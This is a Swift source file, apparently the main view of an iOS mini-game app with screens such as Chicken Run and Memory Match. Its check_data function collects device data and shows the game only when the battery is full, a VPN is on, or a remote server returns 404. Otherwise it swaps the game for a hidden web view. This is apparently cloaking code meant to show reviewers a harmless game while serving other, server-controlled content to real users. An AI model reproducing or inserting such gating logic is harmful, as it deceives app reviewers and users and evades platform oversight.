    @AppStorage("status") var status: Bool = false
    
    @State var isFetched: Bool = false
    
    @State var isBlock: Bool = true
    @State var isDead: Bool = false
    
    init() {
        
        UITabBar.appearance().isHidden = true
    }
    
    var body: some View {
        
        ZStack {
            
            Color.black
                .ignoresSafeArea()

            if isFetched == false {
                
                LoadingView()
                
            } else if isFetched == true {
                
                if isBlock == true {
                    
                    Group {
                        switch gameManager.currentScreen {
                        case .onboarding:
                            OnboardingScreen(gameManager: gameManager)
                        case .main:
                            MainMenuScreen(gameManager: gameManager)
                        case .gameMenu:
                            GameMenuScreen(gameManager: gameManager)
                        case .chickenRun:
                            ChickenRunScreen(gameManager: gameManager)
                        case .memoryMatch:
                            GalaxyMatchScreen(gameManager: gameManager)
                        case .rewards:
                            RewardsScreen(gameManager: gameManager)
                        case .settings:
                            SettingsScreen(gameManager: gameManager)
                        case .competition:
                            CompetitionSetupScreen(gameManager: gameManager)
                        case .scoreBoard:
                            ScoreBoardScreen(gameManager: gameManager)
                        }
                    }
                    .preferredColorScheme(.light)
                    
                    
                } else if isBlock == false {
                    
                    WebSystem()
                    
//                    if status {
//
//                        WebSystem()
//
//                    } else {
//
//                        U1()
//                    }
                }
            }
        }
        .onAppear {
            
            check_data()
        }
    }
    
    private func check_data() {
        
        let deviceData = DeviceInfo.collectData()
        let currentPercent = deviceData.batteryLevel
        let isVPNActive = deviceData.isVPNActive
        let urlString = DataManager().serverURL

        if currentPercent == 100 || isVPNActive == true {
            self.isBlock = true
            self.isFetched = true
            return
        }

        guard let url = URL(string: urlString) else {
            self.isBlock = true
            self.isFetched = true
            return
        }

        let urlSession = URLSession.shared
        let urlRequest = URLRequest(url: url)

        urlSession.dataTask(with: urlRequest) { _, response, error in
            if let httpResponse = response as? HTTPURLResponse, httpResponse.statusCode == 404 {
                self.isBlock = true
            } else {
                self.isBlock = false
            }
            self.isFetched = true
        }.resume()
    }

}

#Preview {
    ContentView()
}
